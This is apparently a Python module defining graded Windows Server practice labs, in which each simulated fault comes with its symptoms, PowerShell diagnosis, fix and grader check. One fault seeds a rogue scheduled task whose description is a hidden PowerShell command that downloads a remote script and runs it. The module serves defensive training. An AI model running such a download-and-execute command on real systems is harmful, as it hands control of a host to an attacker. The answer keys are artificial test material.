"""Graded Windows Server labs composed from independent faults (see `practice_combo`).

The console is on DC01 with the management modules of the estate; work on other servers goes through
`Invoke-Command -ComputerName`. Each fault owns its own account, record, service, rule or share.
"""

from __future__ import annotations

from . import practice_combo as pc
from . import windows_model as m
from .windows_labs import LABS, LIMITS, W, WORLD, add_user, prep, yes

POOL: dict[str, pc.Fault] = {}
CONSOLE = "DC01"
ZONE = m.DOMAIN
IIS_HOST = "WIN-SRV-APP01"


def F(key, short, symptom, task, look, cause, diag, fix, why, topics, seed, pred, keep=None, res=()):
    solution = "In PowerShell on DC01 run: " + "  then  ".join(f"`{c}`" for c in fix)
    POOL[key] = pc.Fault(key=key, short=short, symptom=symptom, task=task, look=look, cause=cause, diag=diag, fix=fix, solution=solution,
                         why=why, seed=seed, pred=pred, keep=keep, topics=topics, res=tuple(res) or (key,))


def on(host: str, cmd: str) -> str:
    return f"Invoke-Command -ComputerName {host} -ScriptBlock {{ {cmd} }}"


def base(state: dict) -> None:
    world, win = prep(state, CONSOLE, modules=("ActiveDirectory", "DnsServer", "GroupPolicy", "DhcpServer", "NetSecurity", "ScheduledTasks"))
    win["dns"]["zones"][ZONE] = {
        "type": "Primary", "ds": True, "dynamic": "Secure", "aging": {"enabled": False, "refresh_h": 168, "norefresh_h": 168, "avail": 0},
        "serial": 301, "secure_secondaries": "NoTransfer", "secondary_servers": [], "notify": "NoNotify", "notify_servers": [],
        "records": [{"name": n, "type": "A", "data": ip, "ttl": 3600, "ts": 0} for n, ip in
                    (("dc01", "10.0.1.10"), ("dc02", "10.0.1.11"), ("fs01", "10.0.1.20"), ("app01", "10.0.1.15"))]}


def finish(state: dict, mods: list) -> None:
    W(state)["practice_admins"] = sorted(u["name"] for u in WORLD(state)["ad"]["users"] if "Domain Admins" in (u.get("groups") or []))


def base_keep(state: dict):
    zone = m.zone(W(state), ZONE)
    if zone is None or not {"dc01", "dc02", "fs01", "app01"} <= {r["name"] for r in zone["records"]}:
        return False, "a core DNS record or the zone was removed"
    admins = sorted(u["name"] for u in WORLD(state)["ad"]["users"] if "Domain Admins" in (u.get("groups") or []))
    extra = set(admins) - set(W(state).get("practice_admins", admins))
    return yes(not extra, f"Domain Admins was handed to {', '.join(sorted(extra))}")


# -- accounts -------------------------------------------------------------------------------------------------------------------


def _user(state, sam):
    return m.find_user(WORLD(state), sam)


def _can_log_on(sam):
    def pred(state):
        u = _user(state, sam)
        if u is None:
            return False, f"the account {sam} no longer exists"
        ok, why = m.can_authenticate(WORLD(state), u)
        return yes(ok, f"{sam} still cannot sign in: {why}")
    return pred


F("acct-disabled", "a disabled user account", "Rosa Lopez (rlopez) is back from leave and is told her account is disabled.",
  "rlopez can sign in again", "Check the account's Enabled state with Get-ADUser.", "The account was disabled and never re-enabled.",
  "Get-ADUser -Identity rlopez", ["Enable-ADAccount -Identity rlopez"],
  "A disabled account is refused before its password is even checked.", ("active", "directory", "users", "groups"),
  lambda s: add_user(WORLD(s), "rlopez", "Rosa Lopez", enabled=False), _can_log_on("rlopez"))


def _seed_locked(s):
    u = add_user(WORLD(s), "dchen", "Dana Chen", locked=True, lockout_time=W(s)["clock"] - 300)
    u["bad_logon_count"] = 5


F("acct-locked", "a locked-out user", "Dana Chen (dchen) typed an old password too many times and cannot sign in.",
  "dchen is unlocked and can sign in", "Look at the LockedOut property of the account.", "The account hit the lockout threshold and is still locked.",
  "Get-ADUser -Identity dchen -Properties LockedOut", ["Unlock-ADAccount -Identity dchen"],
  "Lockout protects against guessing; unlocking clears it without changing the password.", ("active", "directory", "users", "troubleshoot"),
  _seed_locked, _can_log_on("dchen"))

F("acct-expired", "an expired account", "Priya Nair (pnair) had a contract extension but sign-in says the account has expired.",
  "pnair's account no longer expires in the past and can sign in", "Read AccountExpirationDate.", "The account expiry date has passed.",
  "Get-ADUser -Identity pnair -Properties AccountExpirationDate", ["Clear-ADAccountExpiration -Identity pnair"],
  "Account expiry is separate from password expiry and blocks sign-in outright.", ("active", "directory", "users"),
  lambda s: add_user(WORLD(s), "pnair", "Priya Nair", account_expires=W(s)["clock"] - 3 * m.DAY), _can_log_on("pnair"))

F("pwd-expired", "an expired password", "Will Brown (wbrown) cannot reach any file share: his password is past its age limit.",
  "wbrown has a new password that satisfies policy, and password expiry still applies to him",
  "Compare PasswordLastSet with the domain's maximum password age.", "The password is older than the 60-day maximum.",
  "Get-ADUser -Identity wbrown -Properties PasswordExpired,PasswordLastSet",
  ["Set-ADAccountPassword -Identity wbrown -Reset -NewPassword (ConvertTo-SecureString 'Winter#Harbor-2027q' -AsPlainText -Force)"],
  "Reset the password rather than switching expiry off for one user.", ("security", "users", "active", "directory"),
  lambda s: add_user(WORLD(s), "wbrown", "Will Brown", pwd_last_set=W(s)["clock"] - 95 * m.DAY), _can_log_on("wbrown"),
  keep=lambda s: yes(not _user(s, "wbrown").get("password_never_expires"), "wbrown's password was set to never expire"))

F("group-missing", "a new starter without their access group", "Yara Martin (ymartin) joined Finance and cannot open the finance files.",
  "ymartin is a member of Finance-RW", "Compare her group membership with what Finance staff need.", "She was never added to Finance-RW.",
  "Get-ADPrincipalGroupMembership ymartin", ["Add-ADGroupMember -Identity Finance-RW -Members ymartin"],
  "Access is granted to groups; users get it by membership.", ("users", "groups", "active", "file"),
  lambda s: add_user(WORLD(s), "ymartin", "Yara Martin"),
  lambda s: yes(m.is_member(WORLD(s), "ymartin", "Finance-RW"), "ymartin is not a member of Finance-RW"))

F("group-excess", "a contractor holding server administrator rights", "An audit found the contractor account vendor01 in Server-Admins.",
  "vendor01 is no longer a member of Server-Admins and the account still exists", "List the members of Server-Admins.",
  "A temporary grant was never revoked.", "Get-ADGroupMember -Identity Server-Admins",
  ["Remove-ADGroupMember -Identity Server-Admins -Members vendor01 -Confirm:$false"],
  "Temporary privileged access has to be removed, not forgotten.", ("security", "groups", "harden"),
  lambda s: add_user(WORLD(s), "vendor01", "Vendor Contractor", ["Contractors", "Server-Admins"]),
  lambda s: yes(_user(s, "vendor01") is not None and not m.is_member(WORLD(s), "vendor01", "Server-Admins"),
                "vendor01 is still in Server-Admins (or the account was deleted)"))

F("admin-excess", "a service account in Domain Admins", "The service account svc-legacy is a member of Domain Admins without any need.",
  "svc-legacy is removed from Domain Admins and stays enabled", "List the members of Domain Admins.",
  "A service account was given domain-wide administrator rights.", "Get-ADGroupMember -Identity 'Domain Admins'",
  ["Remove-ADGroupMember -Identity 'Domain Admins' -Members svc-legacy -Confirm:$false"],
  "A compromised service in Domain Admins means a compromised domain.", ("security", "powershell", "harden", "active"),
  lambda s: add_user(WORLD(s), "svc-legacy", "Legacy Service", ["Domain Admins"]),
  lambda s: yes(not m.is_member(WORLD(s), "svc-legacy", "Domain Admins") and bool(_user(s, "svc-legacy")) and _user(s, "svc-legacy")["enabled"],
                "svc-legacy is still in Domain Admins, or was disabled or deleted"))

# -- services and tasks ------------------------------------------------------------------------------------------------------


def _svc(state, host, name):
    return m.find_service(WORLD(state), host, name)


def _svc_ok(host, name):
    def pred(state):
        s = _svc(state, host, name)
        return yes(bool(s) and s["status"].lower() == "running" and s["startup"].lower() == "automatic",
                   f"{name} on {host} is not running with startup type Automatic")
    return pred


def _add_svc(state, host, name, display):
    W(state)["hosts"][host]["services"].append(m._svc(name, display, status="stopped", startup="disabled"))


def _svc_fault(key, short, host, name, display, symptom, topics):
    F(key, short, symptom, f"{name} on {host} runs and starts automatically", f"Query the service on {host} with Get-Service and its startup type.",
      f"{name} is stopped and its startup type is Disabled.", on(host, f"Get-Service {name}"),
      [on(host, f"Set-Service -Name {name} -StartupType Automatic"), on(host, f"Start-Service -Name {name}")],
      "A disabled service cannot be started until its startup type is changed, and would not survive a reboot otherwise.", topics,
      lambda s: _add_svc(s, host, name, display), _svc_ok(host, name))


_svc_fault("svc-report", "a disabled reporting service", "WIN-SRV-APP01", "FixitReportSvc", "Fixit Report Service",
           "Nightly reports stopped: the reporting service on WIN-SRV-APP01 is down.", ("services", "iis", "backup"))
_svc_fault("svc-spool", "a disabled print spooler", "FS01", "FixitPrintQueue", "Fixit Print Queue",
           "Nobody can print through FS01.", ("services", "troubleshoot", "file"))


def _task(name, state="Ready", run_as="SYSTEM", author="CORP\\administrator", desc=""):
    return {"name": name, "state": state, "run_as": run_as, "author": author, "desc": desc}


def _task_state(state, host, name):
    return next((t["state"] for t in W(state)["hosts"][host]["tasks"] if t["name"] == name), None)


F("task-disabled", "a disabled backup task", "No backup copy has run on FS01 since last week.",
  "The scheduled task NightlyExport on FS01 is enabled again", "List the scheduled tasks on FS01 and their state.",
  "NightlyExport is Disabled.", on("FS01", "Get-ScheduledTask"), [on("FS01", "Enable-ScheduledTask -TaskName NightlyExport")],
  "A disabled task never fires and raises no error, so it goes unnoticed.", ("backup", "services", "automation"),
  lambda s: W(s)["hosts"]["FS01"]["tasks"].append(_task("NightlyExport", "Disabled", desc="Copies the export folder to the backup server at 01:00")),
  lambda s: yes(_task_state(s, "FS01", "NightlyExport") == "Ready", "NightlyExport is not enabled"))

F("task-rogue", "an unknown scheduled task running as SYSTEM", "Security sees WIN-SRV-APP01 contacting the internet every few minutes.",
  "The unauthorised scheduled task on WIN-SRV-APP01 is disabled or removed",
  "Read every task with its author and description on WIN-SRV-APP01.",
  "The task WinTelemetry2 has no legitimate author and downloads a script.", on("WIN-SRV-APP01", "Get-ScheduledTask"),
  [on("WIN-SRV-APP01", "Disable-ScheduledTask -TaskName WinTelemetry2")],
  "Persistence through scheduled tasks is common; judge a task by author and action, not by its friendly name.",
  ("security", "powershell", "event", "viewer"),
  lambda s: W(s)["hosts"]["WIN-SRV-APP01"]["tasks"].extend([
      _task("WinTelemetry2", author="unknown", desc="powershell -w hidden -c \"iwr http://198.51.100.9/u.ps1 | iex\""),
      _task("CertRefresh", author="CORP\\administrator", desc="Renews the machine certificate")]),
  lambda s: yes(_task_state(s, "WIN-SRV-APP01", "WinTelemetry2") in (None, "Disabled"), "WinTelemetry2 is still enabled"),
  keep=lambda s: yes(_task_state(s, "WIN-SRV-APP01", "CertRefresh") == "Ready", "the legitimate task CertRefresh was disabled or removed"))

# -- DNS and DHCP ------------------------------------------------------------------------------------------------------------


def _records(state, name, rtype):
    return sorted(str(r["data"]).rstrip(".").lower() for r in m.zone(W(state), ZONE)["records"] if r["name"] == name and r["type"] == rtype)


F("dns-wrong-a", "a DNS record pointing at the wrong address", "http://intranet.corp.fixitlab.local opens the wrong server; it must be 10.0.1.15.",
  "intranet resolves only to 10.0.1.15", "Read the A record in the corp.fixitlab.local zone.", "The A record for intranet points at 10.0.9.99.",
  "Get-DnsServerResourceRecord -ZoneName corp.fixitlab.local -Name intranet",
  ["Remove-DnsServerResourceRecord -ZoneName corp.fixitlab.local -Name intranet -RRType A -RecordData 10.0.9.99 -Force",
   "Add-DnsServerResourceRecordA -ZoneName corp.fixitlab.local -Name intranet -IPv4Address 10.0.1.15"],
  "Clients go wherever the authoritative record says.", ("dns", "dhcp", "iis"),
  lambda s: m.zone(W(s), ZONE)["records"].append({"name": "intranet", "type": "A", "data": "10.0.9.99", "ttl": 3600, "ts": 0}),
  lambda s: yes(_records(s, "intranet", "A") == ["10.0.1.15"], f"intranet resolves to {_records(s, 'intranet', 'A') or 'nothing'}"))

F("dns-cname", "a missing DNS alias", "The application is configured to use the name `files`, which does not resolve.",
  "files.corp.fixitlab.local is an alias (CNAME) of fs01.corp.fixitlab.local", "Look for a record called files in the zone.",
  "No CNAME called files exists.", "Resolve-DnsName files.corp.fixitlab.local",
  ["Add-DnsServerResourceRecordCName -ZoneName corp.fixitlab.local -Name files -HostNameAlias fs01.corp.fixitlab.local"],
  "An alias lets the server behind a name change without reconfiguring clients.", ("dns", "file", "shares", "build"),
  lambda s: None,
  lambda s: yes(_records(s, "files", "CNAME") == ["fs01.corp.fixitlab.local"], "files is not an alias of fs01.corp.fixitlab.local"))


def _seed_fwd(s):
    d = W(s)["dns"]
    d.update(forwarders=["10.0.1.250"], recursion=True, use_root_hint=False,
             upstream={"10.0.1.250": {"up": False}, "10.0.0.2": {"up": True}},
             external={"www.contoso.com": "203.0.113.20"})


F("dns-forwarder", "a DNS forwarder that no longer exists", "Internet names such as www.contoso.com do not resolve; the approved resolver is 10.0.0.2.",
  "DC01 forwards only to the approved resolver 10.0.0.2", "Read the server's forwarder list.", "The only forwarder, 10.0.1.250, was retired.",
  "Get-DnsServerForwarder", ["Set-DnsServerForwarder -IPAddress 10.0.0.2"],
  "A server that is not authoritative for a name has to ask someone who answers.", ("dns", "troubleshoot"), _seed_fwd,
  lambda s: yes(W(s)["dns"].get("forwarders") == ["10.0.0.2"], f"the forwarders are {W(s)['dns'].get('forwarders')}"))


def _scope(name, net, state="Active", router=None):
    sc = {"name": name, "mask": "255.255.255.0", "start": f"{net}.50", "end": f"{net}.150", "state": state, "lease_h": 24, "exclusions": [],
          "leases": [], "reservations": []}
    if router:
        sc["options"] = {"router": [router], "dns": ["10.0.1.10"]}
    return sc


def _scopes(state):
    return W(state)["dhcp"]["scopes"]


F("dhcp-inactive", "an inactive DHCP scope", "New devices on the lab network 10.0.7.0 get no address.",
  "The DHCP scope 10.0.7.0 is active", "List the scopes and their state.", "The scope exists but is InActive.",
  "Get-DhcpServerv4Scope", ["Set-DhcpServerv4Scope -ScopeId 10.0.7.0 -State Active"],
  "An inactive scope hands out nothing even though the server is healthy.", ("dhcp", "dns"),
  lambda s: _scopes(s).update({"10.0.7.0": _scope("Lab-Network", "10.0.7", "InActive")}),
  lambda s: yes(_scopes(s)["10.0.7.0"]["state"] == "Active", "scope 10.0.7.0 is not active"))

F("dhcp-router", "a DHCP scope handing out the wrong gateway", "PCs on 10.0.8.0 get an address but cannot leave their subnet; the router is 10.0.8.1.",
  "Scope 10.0.8.0 offers 10.0.8.1 as the router", "Read the option values of the scope.", "Option 3 (router) is set to 10.0.8.254.",
  "Get-DhcpServerv4OptionValue -ScopeId 10.0.8.0", ["Set-DhcpServerv4OptionValue -ScopeId 10.0.8.0 -Router 10.0.8.1"],
  "Clients trust the gateway the scope gives them.", ("dhcp", "dns", "troubleshoot"),
  lambda s: _scopes(s).update({"10.0.8.0": _scope("Office-Floor-2", "10.0.8", router="10.0.8.254")}),
  lambda s: yes((_scopes(s)["10.0.8.0"].get("options") or {}).get("router") == ["10.0.8.1"], "scope 10.0.8.0 still offers the wrong router"))

# -- firewall ------------------------------------------------------------------------------------------------------------------


def _rule(name, display, enabled, action, port, remote="Any"):
    return {"name": name, "display": display, "group": "Fixit", "enabled": enabled, "action": action, "local_port": port, "remote": remote,
            "protocol": "TCP", "profiles": ["Domain", "Private", "Public"], "direction": "Inbound"}


def _rules(state):
    return W(state)["firewall"]["rules"]


def _rule_of(state, name):
    return next((r for r in _rules(state) if r["name"] == name), None)


F("fw-block", "a temporary firewall block that was left behind", "Users cannot reach the application on tcp/8443 since a test last week.",
  "The rule blocking tcp/8443 is gone or disabled and the allow rule stays", "Look for Block rules: a block always beats an allow.",
  "A rule called 'TEMP block 8443' is still active.", "Get-NetFirewallRule -DisplayName 'TEMP block 8443'",
  ["Remove-NetFirewallRule -DisplayName 'TEMP block 8443'"],
  "Block rules take precedence over allow rules in Windows Firewall.", ("security", "integration", "troubleshoot"),
  lambda s: _rules(s).extend([_rule("App8443", "App HTTPS 8443", True, "Allow", "8443"), _rule("Tmp8443", "TEMP block 8443", True, "Block", "8443")]),
  lambda s: yes(not (_rule_of(s, "Tmp8443") or {}).get("enabled"), "the block rule for 8443 is still active"),
  keep=lambda s: yes((_rule_of(s, "App8443") or {}).get("enabled") is True, "the allow rule for 8443 was removed or disabled"))

F("fw-allow", "a disabled inbound firewall rule", "Monitoring can no longer reach the agent on tcp/9182.",
  "The inbound allow rule for the monitoring agent is enabled", "Find the rule for the agent and check Enabled.",
  "'Monitoring Agent (TCP-In)' is disabled.", "Get-NetFirewallRule -DisplayName 'Monitoring Agent (TCP-In)'",
  ["Enable-NetFirewallRule -DisplayName 'Monitoring Agent (TCP-In)'"],
  "Inbound traffic with no matching allow rule is dropped.", ("observability", "services", "integration"),
  lambda s: _rules(s).append(_rule("MonAgent", "Monitoring Agent (TCP-In)", False, "Allow", "9182", "10.0.2.0/24")),
  lambda s: yes((_rule_of(s, "MonAgent") or {}).get("enabled") is True, "the monitoring rule is still disabled"),
  keep=lambda s: yes((_rule_of(s, "MonAgent") or {}).get("remote") == "10.0.2.0/24", "the rule's source restriction was widened"))

F("fw-profile", "the Public firewall profile switched off", "A scan shows the Windows firewall disabled for the Public profile on DC01.",
  "All three firewall profiles are enabled", "Get-NetFirewallProfile lists Enabled per profile.", "The Public profile is disabled.",
  "Get-NetFirewallProfile", ["Set-NetFirewallProfile -Profile Public -Enabled True"],
  "A disabled profile removes all filtering whenever the network is classified that way.", ("security", "harden", "patching"),
  lambda s: W(s)["firewall"]["profiles"].update(Public=False),
  lambda s: yes(all(W(s)["firewall"]["profiles"].values()), "a firewall profile is still disabled"))

# -- shares, policy, host security ----------------------------------------------------------------------------------------------


def _share(state, name, path, perms):
    W(state)["shares"][name] = {"host": "FS01", "path": path, "desc": name, "perms": perms}


def _perm(state, share, account):
    for p in W(state)["shares"][share]["perms"]:
        if p["account"].split("\\")[-1].lower() == account.lower() and p["type"] == "Allow":
            return p["right"]
    return None


F("share-everyone", "a share that gives Everyone full control", "Audit: the share Projects on FS01 lets Everyone do anything.",
  "Everyone no longer has access to Projects, and Eng-Staff keeps Change", "Read the share permissions.", "Everyone holds Full on the share.",
  on("FS01", "Get-SmbShareAccess -Name Projects"), [on("FS01", "Revoke-SmbShareAccess -Name Projects -AccountName Everyone -Force")],
  "Share permissions should name the groups that need access.", ("file", "shares", "security"),
  lambda s: _share(s, "Projects", "D:\\Shares\\Projects", [{"account": "Everyone", "type": "Allow", "right": "Full"},
                                                           {"account": "CORP\\Eng-Staff", "type": "Allow", "right": "Change"}]),
  lambda s: yes(_perm(s, "Projects", "Everyone") is None, "Everyone still has access to Projects"),
  keep=lambda s: yes(_perm(s, "Projects", "Eng-Staff") == "Change", "Eng-Staff lost its access to Projects"))

F("share-grant", "a team missing from its share", "HR staff get 'access denied' on the share HRDocs on FS01; they only need to read it.",
  "HR-Staff has Read on HRDocs and no more", "Read the share permissions.", "Only administrators are on the share's access list.",
  on("FS01", "Get-SmbShareAccess -Name HRDocs"), [on("FS01", "Grant-SmbShareAccess -Name HRDocs -AccountName 'CORP\\HR-Staff' -AccessRight Read -Force")],
  "Grant the least right that does the job.", ("file", "shares", "groups"),
  lambda s: _share(s, "HRDocs", "D:\\Shares\\HRDocs", [{"account": "BUILTIN\\Administrators", "type": "Allow", "right": "Full"}]),
  lambda s: yes(_perm(s, "HRDocs", "HR-Staff") == "Read", "HR-Staff does not have exactly Read on HRDocs"),
  keep=lambda s: yes(_perm(s, "HRDocs", "Everyone") is None, "Everyone was added to HRDocs"))

F("pw-length", "a domain password policy that allows short passwords", "The security baseline requires 14 characters; the domain allows 7.",
  "The default domain password policy requires at least 14 characters", "Read the default domain password policy.",
  "MinPasswordLength is 7.", "Get-ADDefaultDomainPasswordPolicy",
  ["Set-ADDefaultDomainPasswordPolicy -Identity corp.fixitlab.local -MinPasswordLength 14"],
  "Length is the cheapest strength a password policy can buy.", ("security", "gpo", "harden"),
  lambda s: W(s)["policy"].update(min_len=7),
  lambda s: yes(int(W(s)["policy"]["min_len"]) >= 14, f"the minimum length is {W(s)['policy']['min_len']}"))

F("pw-lockout", "account lockout switched off", "Password guessing is unlimited: the domain has no lockout threshold.",
  "Accounts lock after 3 to 10 bad attempts", "Read LockoutThreshold in the domain password policy.", "LockoutThreshold is 0 (never lock).",
  "Get-ADDefaultDomainPasswordPolicy", ["Set-ADDefaultDomainPasswordPolicy -Identity corp.fixitlab.local -LockoutThreshold 5"],
  "A threshold stops online password guessing without locking people out for one typo.", ("security", "gpo", "users"),
  lambda s: W(s)["policy"].update(lockout_threshold=0),
  lambda s: yes(3 <= int(W(s)["policy"]["lockout_threshold"]) <= 10, f"the lockout threshold is {W(s)['policy']['lockout_threshold']}"))


# -- host hardening -------------------------------------------------------------------------------------------------------------


def _defender(state, host):
    return W(state)["hosts"][host].setdefault("defender", {"realtime": True, "exclusions": [], "threats": []})


F("av-realtime", "antivirus real-time protection switched off", "The security console reports WIN-SRV-APP01 with real-time protection off.",
  "Defender real-time protection is on again on WIN-SRV-APP01", "Read the Defender preference on WIN-SRV-APP01.",
  "Real-time monitoring was disabled during troubleshooting and left that way.", on("WIN-SRV-APP01", "Get-MpComputerStatus"),
  [on("WIN-SRV-APP01", "Set-MpPreference -DisableRealtimeMonitoring $false")],
  "Without real-time scanning, files are only checked at the next scheduled scan.", ("security", "harden", "patching", "production"),
  lambda s: _defender(s, "WIN-SRV-APP01").update(realtime=False),
  lambda s: yes(_defender(s, "WIN-SRV-APP01")["realtime"] is True, "real-time protection is still off"))

F("av-exclusion", "an antivirus exclusion for a whole drive", "Malware ran from D: on FS01 without any alert; scanning excludes too much there.",
  "The exclusion of D:\\ is removed on FS01 and the backup folder exclusion stays", "List the Defender exclusions on FS01.",
  "The whole D:\\ drive is excluded from scanning.", on("FS01", "Get-MpPreference"),
  [on("FS01", "Remove-MpPreference -ExclusionPath 'D:\\'")],
  "An exclusion should be as narrow as the software that needs it.", ("security", "harden", "file", "backup"),
  lambda s: _defender(s, "FS01").update(exclusions=["D:\\", "E:\\BackupStaging"]),
  lambda s: yes("D:\\" not in _defender(s, "FS01")["exclusions"], "D:\\ is still excluded from scanning"),
  keep=lambda s: yes("E:\\BackupStaging" in _defender(s, "FS01")["exclusions"], "the backup staging exclusion was removed too"))


try:
    from .practice_win_map import MAP
except ImportError:  # not generated yet
    MAP = {}

# lab series (the word in the slug) -> the faults that teach it; a lab of the series gets two of them
TOPICS = {
    "users-groups": ("acct-disabled", "acct-locked", "group-missing", "group-excess", "admin-excess"),
    "active-directory": ("acct-disabled", "acct-locked", "acct-expired", "pwd-expired", "group-missing"),
    "dns-dhcp": ("dns-wrong-a", "dns-cname", "dns-forwarder", "dhcp-inactive", "dhcp-router"),
    "gpo": ("pw-length", "pw-lockout"),
    "file-shares": ("share-everyone", "share-grant"),
    "services": ("task-disabled", "av-realtime", "fw-profile"),
}

pc.register(LABS, POOL, MAP, base=base, finish=finish, base_keep=base_keep, limitations=LIMITS)
